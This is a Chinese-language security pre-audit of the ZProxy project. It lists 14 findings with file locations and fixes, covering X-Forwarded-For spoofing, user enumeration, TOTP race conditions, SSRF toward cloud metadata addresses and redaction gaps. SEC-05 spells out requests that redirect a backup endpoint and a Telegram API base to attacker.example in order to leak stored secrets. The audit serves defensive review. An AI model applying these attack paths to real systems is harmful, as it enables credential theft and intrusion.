# 预审报告：安全专项（PREAUDIT-security）

- **审查对象**：`/Volumes/SSD/项目/ZProxy/.wt/w11`（`int19`，v0.0.19 集成分支）
- **审查范围**：`internal/master/auth/**`、`internal/master/server/**`（登录/2FA/会话/门户/订阅/管理路径隐藏/上传下载/诊断/日志/审计）、`internal/master/iplist/**`、`internal/master/backup/**`、`internal/master/alerts/**`、`internal/master/routing/**`、`internal/master/certs/**`、`internal/master/releasesync/**`、`internal/master/hub/**`、`internal/master/store/**`（SQL 拼接）、`web/src/**`（前端 XSS 与危险汇聚点）
- **审查方式**：逐文件只读审查 + 源码直核与反驳筛除（站不住的误报已剔除）

## 统计总览

| 严重度 | 数量 | 编号 |
|---|---:|---|
| **高** | 1 | SEC-01 |
| **中** | 7 | SEC-02 ～ SEC-08 |
| **低** | 6 | SEC-09 ～ SEC-14 |
| **合计** | **14** | — |

> **已逐项核实无缺陷的重点领域**：
> - **SQL 注入**：`internal/` 下除 `internal/master/store/` 外无任何 SQL 语句；`store/` 内全部动态表名/列名/排序字段均来自硬编码白名单常量，动态 `IN (...)` 仅拼接 `?` 占位符，所有外部输入均通过参数绑定传递。
> - **前端 XSS**：全仓无 `dangerouslySetInnerHTML`、`outerHTML`、`eval`、`new Function`、`javascript:` 汇聚点；`web/src/status/main.ts` 的 API 文本均经 `esc()` 或 `.textContent` 输出；`UpdateNoticeDialog.tsx` 外链经 `safeReleaseHref()` 校验 `http:`/`https:`；客户端一键导入 scheme 仅拼接硬编码白名单协议。
> - **上传下载与路径穿越**：备份下载严格正则校验 `^zproxy-([0-9]{8}-[0-9]{6})(?:-(manual|pre-restore))?\.db\.gz$` 并 `Lstat` 校验普通文件，恢复接口先鉴权与密码/2FA 复验再落盘，带 512 MiB 上传上限、2 GiB 解压防炸弹及 `X-ZProxy-Request: 1` 头；Agent 安装包/二进制下载校验目录穿越并强制 Ed25519 签名与 SHA-256；GeoData 与 IP 名单下发严格校验 64 位小写 hex 哈希与节点归属。
> - **WebSocket 握手与节点令牌**：节点令牌 256-bit `crypto/rand`、SHA-256 存储、`subtle.ConstantTimeCompare` 校验后才 `websocket.Accept`；使用 `Authorization: Bearer` 认证（不受 CSWSH 影响）；限制 1 MiB 读写上限与 10 秒握手超时。
> - **基础密码学与 Cookie 属性**：密码 bcrypt（72 字节上限）、会话令牌 256-bit 随机 + SHA-256 存库、TOTP 密钥 AES-256-GCM 加密、`secret.key` `0600` 独占创建；管理端与门户 Cookie 均设置 `HttpOnly`、`SameSite=Lax`、`Secure`（依赖 `IsSecureRequest`），无任意 CORS 头，无状态变更 `GET` 接口。

---

## 一、高严重度（1 条）

### SEC-01：默认开启 `trusted_proxies_auto` 导致可通过 Cloudflare 出站或同 VPC 私网伪造 `ClientIP`
- **文件:行号**：`internal/master/config/config.go:53`、`internal/master/config/trusted_proxies.go:21-46,81-139,179-182`、`internal/master/server/server.go:520-532,672-701`
- **利用条件**：使用默认配置（`trusted_proxies_auto: true`），服务直接暴露或位于容器内 Nginx 后。任意公网攻击者可通过免费 Cloudflare Worker 转发请求（出站 IP 落入自动信任的 `CloudflareCIDRs`，同时可携带攻击者控制的 `X-Forwarded-For`）；或从同云 VPC / 宿主机私有网段（被 `DetectLocalPrivateSubnets()` 纳入）发起请求。
- **后果**：`withRealIP` 从右向左剥离可信代理 IP 后直接采信攻击者伪造的 `X-Forwarded-For`（甚至 `127.0.0.1`），导致：
  1. 全面绕过全部基于 IP 的限流（管理登录、门户登录/TOTP、状态页、订阅限流、敏感操作限流），可对多账号进行无限制密码喷洒；
  2. 绕过 `status_page_enabled` 下 `GET /healthz` 的回环限制（`server.go:522` 检查 `ClientIP(r).IsLoopback()`），伪造 `X-Forwarded-For: 127.0.0.1` 即可拿到 `200 ok\n` 探测出后端服务；
  3. 污染审计日志来源 IP，绕过管理员新 IP 登录告警与订阅泄露检测的来源统计。
- **严重度**：高
- **修法**：
  1. `TrustedProxiesAuto` 默认改为 `false`，或将 `CloudflareCIDRs` 拆分为显式开关（启用时提示需在防火墙限制源站仅放行 Cloudflare / 启用 Authenticated Origin Pulls）；
  2. `DetectLocalPrivateSubnets()` 仅识别 Docker 网桥而非所有 RFC1918 网卡；
  3. `GET /healthz` 改用 `remoteAddr(r).IsLoopback()`（真实 TCP 对端地址）而非 `ClientIP(r).IsLoopback()`。

---

## 二、中严重度（7 条）

### SEC-02：未认证 `GET /api/portal/config` 与根路径 `/api/portal/*` 绕过状态页伪装并泄露隐藏的 `portal_path`
- **文件:行号**：`internal/master/server/admin_path.go:105-107,140-153`、`internal/master/server/portal.go:287-289,435-450`（关联：`admin_path.go:102` + `install.go:36-54` 使 `/dl/install-agent.sh` 在状态页模式下仍可识别）
- **利用条件**：开启 `status_page_enabled = true` 或配置了自定义非根 `portal_path`；攻击者无需登录，直接请求 `GET /api/portal/config` 或 `POST /api/portal/auth/login`。
- **后果**：`isAdminPathExempt` 无条件放行根路径 `/api/portal/*`。未认证访问 `GET /api/portal/config` 直接返回 `{"admin_path_custom":true,"portal_base":"/secret-portal","portal_path":"/secret-portal","status_page_enabled":true}`，完整泄露隐藏的自定义门户路径并暴露服务器为 ZProxy（注：不会泄露自定义 `admin_path` 的具体值）；同时所有门户接口仍可在根路径 `/api/portal/*` 直接调用。
- **严重度**：中
- **修法**：当 `portal_path != "/"` 或 `status_page_enabled == true` 时，`isAdminPathExempt` 不再放行根路径 `/api/portal/*`，强制通过 `<portal_path>/api/portal/*`（`withAdminPath` 第 145-153 行已支持前缀剥离）访问，根路径返回 404 / 伪装 404。

### SEC-03：门户与管理端登录锁定仅对已存在用户计数，导致确定性用户名枚举
- **文件:行号**：`internal/master/server/portal_auth.go:44-69`（`portalMaxFails = 5` < IP 限流 `10/5m`）、`internal/master/auth/totp_service.go:270-293`（`maxUserLoginFailures = 10`）
- **利用条件**：未认证攻击者可访问 `POST /api/portal/auth/login`（单 IP 对每个待测用户名发 6 次请求）或管理端登录接口（跨 IP/时间窗发 11 次请求）。
- **后果**：虽然两端均执行了 `dummyHash` bcrypt 以消除时序差异，但 `portal_auth.go:56-58` 仅在 `err == nil`（用户存在）时调用 `s.portal.recordFail`。同一 IP 第 6 次失败时（尚未触及 10 次 IP 限流），存在的门户账号稳定返回 `429 account_locked`，不存在的用户名仍返回 `401 invalid_credentials`，可 100% 枚举有效用户名（管理端同理）。
- **严重度**：中
- **修法**：对不存在的用户名同样按 `(username, ip)` 记入受上限保护的失败表，或登录失败统一返回 `401 invalid_credentials` 而不向客户端区分 `account_locked`。

### SEC-04：登录与门户 TOTP 验证存在 TOCTOU 并发竞态，可突破单次 challenge 尝试上限与限流
- **文件:行号**：`internal/master/server/portal_auth.go:39-69,118-170`、`internal/master/auth/totp_service.go:266-293`
- **利用条件**：未认证攻击者并发发送多条 HTTP 请求（服务端未限制单 IP/单账号登录并发度）。
- **后果**：
  1. `handlePortalLoginTOTP` 在第 118 行只读检查 `limiter.Allow`，且直到第 158-165 行 `verifyPortalTOTPOrRecovery` 返回之后才递增 `pending.attempts`（对比管理端 `VerifyLoginTOTP` 已在校验前原子递增 `ch.attempts++`）。并发携带同一 `pending_token` 发送多个验证码可绕过 5 次上限；
  2. 管理端 `LoginStep1` 与门户 `handlePortalLogin` 均在 ~60-100ms 的 `bcrypt` 之前检查限流/锁定、在之后才计数，一波并发请求可全部通过前置检查，放大单窗口密码猜测次数。
- **严重度**：中
- **修法**：`handlePortalLoginTOTP` 在校验前于 `s.portal.mu` 锁内原子递增 `p.attempts++`（超限即删）；登录接口在进入 `bcrypt` 前使用 `AllowAndRecord` 或增加单 IP/单用户名并发数限制。

### SEC-05：远程备份与 Telegram 告警可通过覆盖目标地址将「只写掩码密钥」明文外泄
- **文件:行号**：`internal/master/server/backup_remote.go:135-156`、`internal/master/backup/remote_ops.go:28-55`、`internal/master/backup/remote_webdav.go:53-57,301-307`、`internal/master/alerts/channels_rules.go:113-156`、`internal/master/alerts/sender.go:277-306`
- **利用条件**：已获取管理员会话（如会话劫持），目标系统已配置 WebDAV 远程备份或 Telegram 告警渠道（界面将密码/`bot_token` 掩码为 `***`）。
- **后果**：
  1. 调用 `POST /api/backups/remote/test` 传入 `{"type":"webdav","endpoint":"https://attacker.example"}`（省略 `secret_key` 或传 `"***"`），服务端会将攻击者 `endpoint` 与库中解密后的真实 WebDAV 密码合并并立即向 `attacker.example` 发出带 `Authorization: Basic <base64(user:明文密码)>` 的请求，既不修改已保存配置也**不产生任何审计日志**；
  2. 调用 `PUT /api/alerts/channels/{id}` 仅修改 Telegram 渠道的 `config.api_base_url` 为 `https://attacker.example`（省略 `secret`），系统保留原加密 `bot_token`；随后调用 `/test` 即把明文 `bot_token` 拼进 URL 发往攻击者服务器。
- **严重度**：中
- **修法**：当 `endpoint`（含 `TestRemote` 临时覆盖）或 `api_base_url` 相对已持久化的值发生变更时，禁止继承已存加密密钥，必须要求调用方重新提供 `secret_key`/`secret`；同时为 `handleTestBackupRemote` 补充审计日志。

### SEC-06：远程备份 S3/WebDAV 客户端缺少 SSRF 防护且非 2xx 错误体最多回显 8 MiB
- **文件:行号**：`internal/master/backup/remote_s3.go:86-88,147-150,189-200`、`internal/master/backup/remote_webdav.go:47-49,138-141,181-195`、`internal/master/server/backup_remote.go:135-192`
- **利用条件**：已登录管理员调用 `POST /api/backups/remote/test`（支持一次性未保存 `endpoint`）或配置后调用 `GET /api/backups/remote/files`。
- **后果**：S3 与 WebDAV 客户端均直接使用裸 `&http.Client{Timeout: 10 * time.Minute}`，无 IP/主机校验、跟随 10 次重定向且未禁用环境变量代理；同时 `List` 在非 2xx 时读取最多 8 MiB 响应体并原样拼入错误返回给 API（`Put`/`Get`/`Delete` 回显 4 KiB），可对回环、云元数据（`169.254.169.254`、`100.100.100.200`、`fd00:ec2::254`）及内网服务发起 `GET`/`PUT`/`DELETE`/`MKCOL`/`PROPFIND` SSRF 并读回响应内容。
- **严重度**：中
- **修法**：接入带安全 `DialContext` 的 `http.Client`，强制拦截回环、链路本地、多播、未指定与云元数据地址（含 IPv6 过渡前缀），禁用跨主机重定向，并将上游错误体截断/脱敏后再返回前端。

### SEC-07：GeoData 更新下载（`GeoService.Update`）使用裸 `http.Client`，存在 SSRF 与重定向/DNS Rebinding 风险
- **文件:行号**：`internal/master/routing/geodata.go:57,130-144`、`internal/master/server/routing_geodata.go:47-56,71-100,139-164`
- **利用条件**：已登录管理员通过 `PUT /api/geodata/settings` 将 `geosite_source` 或 `geoip_source` 设为自定义 URL，并触发 `POST /api/geodata/update`。
- **后果**：校验仅检查 `http`/`https` 协议与非空 host；下载使用裸 `http.Client`，跟随重定向且无解析后 IP 检查，错误信息直接回显 HTTP 状态码或连接错误，可用于探测内网端口/服务及访问云元数据端点。
- **严重度**：中
- **修法**：复用类似 `iplist/fetch.go` 的 SSRF 防护 `http.Client`（单次解析校验 IP 后直连字面 IP、`Proxy: nil`、校验重定向目标）。

### SEC-08：ACME 客户端允许任意 `http://`/`https://` `directory_url` 且使用裸 `http.Client`，存在 SSRF
- **文件:行号**：`internal/master/certs/service.go:149,397-413`、`internal/master/certs/acme.go:63-66,84,136,142`
- **利用条件**：已登录管理员通过 `PUT /api/acme-settings` 设置任意 `directory_url`，随后触发 `POST /api/certificates/acme`。
- **后果**：`SetACMEConfig` 允许任意 `http://`/`https://` 地址，`acmeHTTPClient` 无任何 IP 限制且跟随重定向；攻击者还可架设恶意目录 JSON，将 `newNonce`/`newAccount`/`newOrder` 子端点指向回环、私网或云元数据地址，诱导主控发起 GET/HEAD/POST SSRF。
- **严重度**：中
- **修法**：生产环境强制 `directory_url` 为 `https://`，并为 `acmeHTTPClient` 配备拦截回环/私网/链路本地/云元数据/IPv6 过渡前缀的安全 `DialContext` 与重定向校验。

---

## 三、低严重度（6 条）

### SEC-09：告警 Webhook/Telegram SSRF 过滤器在配置 `HTTP_PROXY` 时被绕过，且漏拦 IPv6 过渡前缀
- **文件:行号**：`internal/master/alerts/sender.go:74-86,95`
- **利用条件**：已登录管理员配置 Webhook 或 Telegram `api_base_url` 并触发测试；绕过 A 需主控环境设置了 `HTTP_PROXY`/`HTTPS_PROXY`，绕过 B 需宿主机具备 NAT64/6to4/Teredo 路由。
- **后果**：`Proxy: http.ProxyFromEnvironment` 会使 `DialContext` 仅校验代理地址而非目标地址，绕过 `isBlockedAlertIP`；且 `isBlockedAlertIP` 未拦截 `64:ff9b::/96`、`2002::/16`、`::/96`、`2001::/32` 内嵌的回环/链路本地 IPv4，测试结果最多回显 1 KiB 非 2xx 响应体。
- **严重度**：低（若生产环境配置了 `HTTP_PROXY` 则升为中）
- **修法**：将 `newSafeAlertHTTPClient` 的 `Proxy` 置为 `nil`，并抽公共 `isBlockedIP` 补齐 IPv6 过渡前缀校验（与 `iplist/fetch.go` 一致）。

### SEC-10：`agent_release_proxy` 未禁止链路本地与云元数据地址
- **文件:行号**：`internal/master/server/settings.go:459-473`、`internal/master/releasesync/sync.go:166-180`、`internal/master/server/upgrades.go:187-198`
- **利用条件**：已登录管理员通过 `PUT /api/settings` 配置 `agent_release_proxy` 并调用 `POST /api/agent-releases/check`。
- **后果**：仅校验代理协议与非空 host，可诱导主控向 `169.254.169.254`、`100.100.100.200`、`fd00:ec2::254` 等云元数据或链路本地地址发起连接并通过错误信息探测状态（注：自建环境可能合法使用 `127.0.0.1` 本地代理，故仅链路本地与云元数据明确不安全）。
- **严重度**：低
- **修法**：在 `BuildProxyHTTPClient` 的 `DialContext` 中拒绝链路本地（`169.254.0.0/16`、`fe80::/10`）与云元数据 IP（`100.100.100.200`、`fd00:ec2::254`）。

### SEC-11：管理端开启/绑定 TOTP 缺少当前密码复验与敏感操作限流
- **文件:行号**：`internal/master/server/auth_totp.go:98-159`
- **利用条件**：攻击者持有已劫持的管理员会话 Cookie，且管理员尚未开启 TOTP。
- **后果**：与 `handleTOTPDisable` 和 `handlePortalTOTPSetup` 不同，`handleTOTPSetup` / `handleTOTPEnable` 既不校验当前密码也不调用 `allowSensitiveOp`。窃取会话者可直接绑定自己的 TOTP 密钥，将合法管理员锁出后台（需 CLI `reset-totp` 恢复）。
- **严重度**：低
- **修法**：`handleTOTPSetup` 要求提交当前 `password` 校验，并对 `handleTOTPSetup`、`handleTOTPEnable` 接入 `s.allowSensitiveOp`。

### SEC-12：订阅安全项 `disable_long_link` 未生效，且 `subLimiter` 先于 `IsBanned` 执行存在表满 DoS 风险
- **文件:行号**：`internal/master/server/sub_security.go:26,40`、`internal/master/server/sub_security_handlers.go:20,35-37`、`internal/master/server/subscriptions.go:55-70,183-231`
- **利用条件**：(a) 管理员开启 `disable_long_link: true`；(b) 未认证攻击者从多 IP（默认约 274 个 IP，或在关闭 IP 限流/私网免限流时单 IP）在 1 分钟内向 `/sub/<随机串>` 灌入 >16,384 个不同 token。
- **后果**：(a) `servePublicSubscription` 从未读取 `DisableLongLink`，长链接仍可正常拉取，安全开关静默失效；(b) `s.subLimiter.Allow(cred)`（第 208 行，上限 16,384 条且满表 fail-closed）先于 `s.subSec.IsBanned(ip)`（第 227 行）与有效用户查询执行，满表后所有未在表中的合法订阅用户均收到 429。
- **严重度**：低
- **修法**：按产品设计落实现有 `DisableLongLink` 开关（或从配置中移除）；将 `IsBanned(ip)` 提前至最前，并将按 token 的 `subLimiter` 移到确认用户存在之后再计数。

### SEC-13：日志与审计脱敏的 3 处边界遗漏
- **文件:行号**：`internal/master/server/reqlog.go:55-64`、`internal/master/store/config_history.go:121-153`、`internal/master/backup/remote.go:86-95` + `internal/master/server/backup_remote.go:120-128`
- **利用条件**：(a) 请求包含双斜杠 `/sub//<token>` 且攻击者可读主控日志；(b) 管理员或数据库读者查看 SS2022 入站的 `config_history`；(c) 管理员在远程备份 `endpoint` URL 中误填 `https://user:pass@host/dav` 或 `?token=...`。
- **后果**：(a) `redactSubPath` 见 `segs[i+1] == ""` 跳过脱敏，明文订阅令牌落入 `INFO` 日志（`ServeMux` 仍会 301 重定向到规范路径使客户端无感）；(b) `sensitiveKeyTokens` 漏了 `server_key`，历史轮换的 SS2022 服务端密钥明文留存在 `config_history`；(c) `RemoteSettings.Masked()` 未剥离 `Endpoint` 中的 userinfo/query，明文凭据进入 `audit_logs` 与 `GET /api/backups`。
- **严重度**：低
- **修法**：(a) `redactSubPath` 匹配 `sub`/`s` 后跳过连续空段再脱敏首个非空段；(b) `sensitiveKeyTokens` 补入 `"server_key"` 与 `"passphrase"`；(c) `RemoteSettings.Validate()` 拒绝 `u.User != nil`，并在 `Masked()` 与审计日志中剥离 URL userinfo/query。

### SEC-14：认证与 CSRF 纵深防御加固项
- **文件:行号**：`internal/master/server/auth.go:39`、`internal/master/auth/totp.go:26-29,185-191`、`internal/master/auth/totp_service.go:673-697`、`internal/master/server/portal.go:63`、`internal/master/server/portal_auth.go:271-313`
- **利用条件**：需配合其他前提（如 SQLite 数据库文件泄露、或攻击者已拿到密码修改前生成的在途 TOTP challenge，或主控在 30 秒窗口内重启）。
- **后果**：
  1. `withAPIGuard` 的 `isMutating` 仅校验 `POST`/`PUT`/`DELETE`，遗漏 `PATCH`（当前因无 CORS 头且 `PATCH` 非简单请求 + `SameSite=Lax` 不可被浏览器跨站利用，属纵深防御缺口）；
  2. 8 位恢复码（31 字符集，约 39.6 bit 熵）仅做无盐 `SHA-256("recovery:" + norm)`，数据库单独泄露时可离线 GPU 穷举；
  3. 修改密码未清理内存中在途的 TOTP 登录 challenge；门户修改密码未在开启 2FA 时要求 TOTP 复验；门户 TOTP 防重放 `lastStep` 仅存内存，主控重启后 30 秒内可能被重放。
- **严重度**：低
- **修法**：`isMutating` 补充 `http.MethodPatch`；恢复码改用 `HMAC-SHA256(subKey, ...)` 或加盐哈希；改密时清空该用户的在途 TOTP challenge；门户 `lastStep` 持久化到 `users` 表并在开启 2FA 时于改密流程校验 TOTP。
